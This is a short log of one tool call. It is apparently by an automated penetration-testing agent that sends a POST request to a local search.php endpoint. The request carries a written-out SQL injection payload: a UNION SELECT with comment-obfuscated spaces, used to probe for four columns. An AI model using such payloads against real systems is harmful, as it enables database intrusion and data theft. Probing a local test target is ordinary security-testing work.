# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, test UNION SELECT with 4 columns","directly_call_identifier":"sqli_union_select_4_columns","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username='/**/UNION/**/SELECT/**/1,2,3,4--/**/","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"identifier":"sqli_union_select_4_columns","next_movements":[{"id":"sqli_test_4_columns","op":"doing"}]}
```

